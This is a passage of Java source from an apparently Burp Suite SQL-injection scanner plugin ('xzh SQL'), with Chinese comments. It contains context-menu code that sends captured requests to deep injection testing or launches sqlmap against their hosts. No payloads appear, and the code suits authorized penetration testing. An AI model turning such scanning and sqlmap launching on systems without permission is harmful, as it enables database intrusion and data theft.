        for (ParamDialog.Pick pk : picks) {
            submit(pk.message, Scanner.RIGHT_CLICK, PluginState.MODE_DEEP, pk.keys);
            params += pk.keys.size();
        }
        log(params == 0
                ? "[xzh SQL] 没有勾选任何参数"
                : "[xzh SQL] 选择参数发送到深度检测：" + picks.size() + " 条请求，共 " + params + " 个参数");
    }

    /**
     * 左表（原始流量）某行的右键菜单：转发深度检测 / 选择参数深度检测 / 发送到 sqlmap，
     * 以及原有的 停止该请求 / 删除该记录。
     * 在插件自己的表格里也能把扫过的请求重新发去深度检测或 sqlmap，不用回到 Proxy 历史里找。
     */
    public JPopupMenu sourceRowPopup(final LogEntry entry) {
        JPopupMenu popup = new JPopupMenu();
        final String md5 = entry.dataMd5;

        JMenuItem deepItem = new JMenuItem("发送到深度检测");
        deepItem.addActionListener(e -> {
            if (!state.pluginOn) {
                log("插件xzh SQL关闭状态！");
                return;
            }
            boolean hasResp = false;
            try {
                hasResp = entry.requestResponse != null && entry.requestResponse.hasResponse();
            } catch (Exception ignore) {
                hasResp = false;
            }
            if (!hasResp) {
                log("[xzh SQL] 该记录没有响应包，无法对比，已跳过");
                return;
            }
            submit(entry.requestResponse, Scanner.RIGHT_CLICK, PluginState.MODE_DEEP, null);
            log("[xzh SQL] 已把该记录发送到深度检测");
        });
        popup.add(deepItem);

        // 完整流程：忽略「扫到即停」，命中也把剩余模板全部发完
        JMenuItem deepFullItem = new JMenuItem("发送到深度检测(完整流程)");
        deepFullItem.addActionListener(e -> {
            if (!state.pluginOn) {
                log("插件xzh SQL关闭状态！");
                return;
            }
            boolean hasResp = false;
            try {
                hasResp = entry.requestResponse != null && entry.requestResponse.hasResponse();
            } catch (Exception ignore) {
                hasResp = false;
            }
            if (!hasResp) {
                log("[xzh SQL] 该记录没有响应包，无法对比，已跳过");
                return;
            }
            submit(entry.requestResponse, Scanner.RIGHT_CLICK, PluginState.MODE_DEEP, null, true);
            log("[xzh SQL] 已把该记录发送到深度检测(完整流程)，扫到即停对本次不生效");
        });
        popup.add(deepFullItem);

        JMenuItem pickDeepItem = new JMenuItem("选择参数发送到深度检测...");
        pickDeepItem.addActionListener(e -> pickAndSubmitDeep(Collections.singletonList(entry.requestResponse)));
        popup.add(pickDeepItem);

        JMenuItem sqlmapItem = new JMenuItem("发送到 sqlmap");
        sqlmapItem.addActionListener(e -> {
            try {
                if (entry.requestResponse == null || entry.requestResponse.request() == null) {
                    return;
                }
                sendToSqlmap(
                        Collections.singletonList(entry.requestResponse.request().toByteArray().getBytes()),
                        Collections.singletonList(hostOf(entry.requestResponse.request())));
            } catch (Exception ex) {
                log("[xzh SQL] 读取请求失败，已跳过: " + ex);
            }
        });
        popup.add(sqlmapItem);

        popup.addSeparator();

        JMenuItem endItem = new JMenuItem("end this data(停止该请求)");
        endItem.addActionListener(new ActionListener() {
            @Override
            public void actionPerformed(ActionEvent e) {
                state.cancel(md5);
                sourceModel.setStateByMd5(md5, "手动停止");
            }
        });
        popup.add(endItem);

        JMenuItem delItem = new JMenuItem("删除该记录");
        delItem.addActionListener(new ActionListener() {
            @Override
            public void actionPerformed(ActionEvent e) {
                sourceModel.removeByMd5(md5);
            }
        });
        popup.add(delItem);

        theme(api.userInterface(), popup, deepItem, deepFullItem, pickDeepItem, sqlmapItem, endItem, delItem);
        return popup;
    }

    /** 只留有响应包的请求（没有响应就没有对比基准）；编辑器里只有请求一半的，按请求字节配对补齐 */
    private List<HttpRequestResponse> withResponse(List<HttpRequestResponse> messages) {
        List<HttpRequestResponse> usable = new ArrayList<HttpRequestResponse>();
        for (HttpRequestResponse m : messages) {
            boolean ok = false;
            try {
                ok = m != null && m.request() != null && m.hasResponse() && m.response() != null;
            } catch (Exception ignore) {
                ok = false;
            }
            if (ok) {
                usable.add(m);
                continue;
            }
            // 消息编辑器（尤其插件自己的下方 Request/Response 编辑器）右键发来的消息可能只有请求：
            // 编辑器只展示了一半。按请求字节找到表里带响应包的同一记录补齐，
            // 否则"在插件里右键转发深度检测"会被这里的响应校验静默跳过，表象就是发不出去
            HttpRequestResponse paired = pairedResponse(m);
            if (paired != null) {
                usable.add(paired);
            } else {
                log("[xzh SQL] 该请求没有响应包，无法对比，已跳过");
            }
        }
        return usable;
    }

    /** 按请求字节匹配带响应包的记录：优先当前在下方编辑器里显示的那条，找不到再扫左表 */
    private HttpRequestResponse pairedResponse(HttpRequestResponse m) {
        byte[] reqBytes;
        try {
            if (m == null || m.request() == null) {
                return null;
            }
            reqBytes = m.request().toByteArray().getBytes();
        } catch (Exception e) {
            return null;
        }
        HttpRequestResponse candidate = currentEntry != null ? currentEntry.requestResponse : null;
        if (hasPairedResponse(candidate, reqBytes)) {
            return candidate;
        }
        for (int i = 0; i < sourceModel.getRowCount(); i++) {
            LogEntry e = sourceModel.get(i);
            if (e != null && hasPairedResponse(e.requestResponse, reqBytes)) {
                return e.requestResponse;
            }
        }
        return null;
    }

    private static boolean hasPairedResponse(HttpRequestResponse rr, byte[] reqBytes) {
        try {
            return rr != null && rr.request() != null && rr.hasResponse() && rr.response() != null
                    && java.util.Arrays.equals(rr.request().toByteArray().getBytes(), reqBytes);
        } catch (Exception e) {
            return false;
        }
    }

    private JMenuItem sendItem(String text, final int mode, final List<HttpRequestResponse> messages) {
        JMenuItem item = new JMenuItem(text);
        item.addActionListener(e -> {
            if (!state.pluginOn) {
                log("插件xzh SQL关闭状态！");
                return;
            }
            int queued = 0;
            for (HttpRequestResponse m : withResponse(messages)) {
                submit(m, Scanner.RIGHT_CLICK, mode, null);
                queued++;
            }
            log("[xzh SQL] 右键发送 " + queued + " 条到「" + text + "」，仅本次生效，不改变界面上选中的模式");
        });
        return item;
    }

    /** 右键"发送到 sqlmap"：确认命令 → 记住命令 → 写请求文件并在新终端里执行 */
    private void sendToSqlmap(List<byte[]> requests, List<String> hosts) {
        if (requests.isEmpty()) {
            log("[xzh SQL] 没有可发送到 sqlmap 的请求");
            return;
        }
        java.util.function.Consumer<String> out = api.logging()::logToOutput;
        String preview = SqlmapLauncher.previewPath(SqlmapLauncher.baseDir(), hosts.get(0));
        String template = SqlmapDialog.choose(splitPane, api.userInterface(), state.sqlmapCommand, preview);
        if (template == null) {
            return; // 取消
        }
        if (template.isEmpty()) {
            log("[xzh SQL] sqlmap 命令为空，未执行。请在侧栏填写命令，例如 " + SqlmapLauncher.detectCommand());
            return;
        }
        if (!template.contains(SqlmapLauncher.PLACEHOLDER)) {
            out.accept("[xzh SQL] 注意：命令里没有 " + SqlmapLauncher.PLACEHOLDER + "，sqlmap 不会读取这次的请求");
        }
        // 记住这次的命令
        state.sqlmapCommand = template;
        sqlmapField.setText(template);
        persist("[xzh SQL] sqlmap 命令已保存");
        SqlmapLauncher.launch(template, requests, hosts, SqlmapLauncher.baseDir(), out);
    }

    private static String hostOf(HttpRequest req) {
        try {
            String host = req.headerValue("Host");
            if (host != null && !host.trim().isEmpty()) {
                return host.trim();
            }
            return req.httpService() == null ? "request" : req.httpService().host();
        } catch (Exception e) {
            return "request";
        }
    }

    // ------------------------------------------------------------------
    // 表格
    // ------------------------------------------------------------------

    private class Table extends JTable {
        Table(TableModel tableModel) {
            super(tableModel);
            // 右键菜单：end this data / 删除记录
            addMouseListener(new MouseAdapter() {
                @Override
                public void mousePressed(MouseEvent e) {
                    maybeShowPopup(e);
                }

                @Override
                public void mouseReleased(MouseEvent e) {
                    maybeShowPopup(e);
                }

                private void maybeShowPopup(MouseEvent e) {
                    if (!e.isPopupTrigger()) {
                        return;
                    }
                    int row = rowAtPoint(e.getPoint());
                    if (row < 0) {
                        return;
                    }
                    setRowSelectionInterval(row, row);
                    LogEntry entry = sourceModel.get(row);
                    if (entry == null) {
                        return;
                    }
                    JPopupMenu popup = sourceRowPopup(entry);
                    popup.show(e.getComponent(), e.getX(), e.getY());
                }
            });
        }

        @Override
        public void changeSelection(int row, int col, boolean toggle, boolean extend) {
            LogEntry logEntry = sourceModel.get(row);
            if (logEntry != null) {
                attackModel.setFilter(logEntry.dataMd5);
                displayEntry(logEntry);
            }
            super.changeSelection(row, col, toggle, extend);
        }
    }

    private class Table_log2 extends JTable {
        Table_log2(TableModel tableModel) {
            super(tableModel);
        }

        @Override
        public void changeSelection(int row, int col, boolean toggle, boolean extend) {
            LogEntry logEntry = attackModel.getDisplay(row);
            if (logEntry != null) {
                displayEntry(logEntry);
            }
            super.changeSelection(row, col, toggle, extend);
        }
    }

    /** 当前在下方编辑器里显示的记录：编辑器右键转发时用它补齐响应包 */
    private volatile LogEntry currentEntry;

    /** 在下方的请求/响应编辑器里显示某一行 */
    private void displayEntry(LogEntry entry) {
        this.currentEntry = entry;
        try {
            HttpRequestResponse rr = entry.requestResponse;
            if (rr == null) {
                return;
            }
            HttpRequest req = rr.request();
            if (req != null) {
                requestViewer.setRequest(req);
            }
            if (rr.hasResponse() && rr.response() != null) {
                responseViewer.setResponse(rr.response());
            }
        } catch (Exception e) {
            log("[xzh SQL] 显示请求/响应失败: " + e);
        }
    }

    // ------------------------------------------------------------------
    // 日志
    // ------------------------------------------------------------------

    private long lastQueueWarn = 0;

    private void log(String msg) {
        try {
            api.logging().logToOutput(msg);
        } catch (Exception ignore) {
            // Burp 退出中
        }
    }

    private void logThrottled(String msg) {
        long now = System.currentTimeMillis();
        if (now - lastQueueWarn > 5000) {
            lastQueueWarn = now;
            log(msg);
        }
    }
}
